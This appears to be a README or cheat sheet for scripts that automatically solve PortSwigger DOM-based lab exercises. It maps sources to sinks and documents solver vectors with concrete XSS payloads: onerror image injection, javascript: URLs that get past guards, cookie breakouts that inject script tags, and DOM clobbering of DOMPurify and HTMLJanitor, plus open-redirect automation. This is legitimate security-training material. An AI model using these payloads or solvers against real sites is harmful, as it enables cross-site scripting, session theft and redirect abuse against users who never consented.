# DOM-based

## Recon: find sources & sinks first

```
python -m lib.dom.scan <lab-url>
```

Fetches the page + its external `.js`, lists every source/sink hit with `file:line`.
Pair a listed source (attacker input) with a listed sink (dangerous op), then exploit per sink:

Sources to look for: `location.*` / `document.URL` / `document.referrer` / `document.baseURI`,
`window.name`, `addEventListener('message')` (`e.data`), `document.cookie`,
`localStorage`/`sessionStorage`, `history.state`.

Sink → exploit (one line each):

- `eval` / `Function` / `setTimeout|setInterval(string)` → inject a JS expression (arbitrary exec).
- `innerHTML` / `outerHTML` / `document.write` / `insertAdjacentHTML` / parse-to-DOM → `<img src=1 onerror=...>` (`<script>` won't run via innerHTML; `document.write` can also break out of the current tag).
- jQuery `$()` / `.html()` / `.append()` → same as innerHTML; `$(location.hash)` selector→HTML injection.
- `location=` / `.assign` / `.replace` / `window.open` → open redirect; `javascript:` URL for same-doc XSS.
- `.src=` / `.href=` / `.action=` / `setAttribute('href'|'src')` → `javascript:` URI (href) or iframe `src`.
- `XHR.open` / `fetch` / `setRequestHeader` → request URL / header poisoning.
- `WebSocket()` → WebSocket-URL poisoning.
- `JSON.parse` → client-side JSON injection; `document.evaluate` → XPath injection; `executeSql` → client-side SQLi.
- `document.cookie=` → cookie manipulation (XSS on another page); `document.domain=` → SOP relaxation.
- `FileReader.readAs*` → local file-path manipulation; `RegExp()` → ReDoS.

When a sink matches a built lab below, use its solver; otherwise exploit by hand from the mapping.

## Script execution (driver)

```
python <lab>/solve.py <lab-url> <exploit-url> [--vector <name>]
```

One driver, `--vector` registry: `build(js)` → `deliver(ctx)` → loadable URL → `browser.fired`.

- `web-msg-markup` — `innerHTML` sink: `<img src=1 onerror={js}>`.
- `web-msg-js-url` — `location.href` sink w/ `indexOf('http:')` guard: `javascript:{js}//http:`.
- `web-msg-json` — `JSON.parse`→`iframe.src`: `{"type":"load-channel","url":"javascript:{js}"}`.
- `cookie` — URL param → `document.cookie` → reflected: breakout `'><script>{js}</script>` appended to `--path` (`/product?productId=N`); iframe redirects to `/` to fire.
- `clobber-anchor` — DOMPurify, `cid:` allows `"`: two `<a id=defaultAvatar>` clobber `defaultAvatar.avatar`. Posts to `--path`, **fires only in the lab browser (Chrome), alert()**. No exploit server.
- `clobber-form` — HTMLJanitor: `<input id=attributes>` clobbers `form.attributes`; `<form id=x onfocus={js}>` fires via `#x` fragment from the delivered iframe.

`--path` is the page the vector acts on; pin it per lab in solve.py (`/post?postId=N`, `/product?productId=N`).

Blocker → knob:

- `no payload fired` but delivered → victim solves it; reload the lab (clobber-anchor: open the post in Chrome).
- `comment rejected` / `comment form not found` → `--path /post?postId=<n>` (quote it in zsh: `'/post?postId=3'`).
- Different sink/guard → `--payload '<raw message|comment|body fragment>'` (keeps the vector's delivery).
- `--js` defaults to `print()`; `--no-deliver` to only store.

## Open redirection (redirect.py)

```
python portswigger/labs/dom/open-redirection/solve.py <lab-url> <exploit-url>
```

Tries each redirect param, clicks the trigger, confirms the browser lands on the target (oracle = `landed`, not `fired`).

- `no redirect fired` → `--click '<selector>'` (trigger is not "Back to Blog") or `--param <name>` (any name).
- `--path` carries the base page+query (default `/post?postId=1`); the target is appended as `&<param>=<exploit>/`.
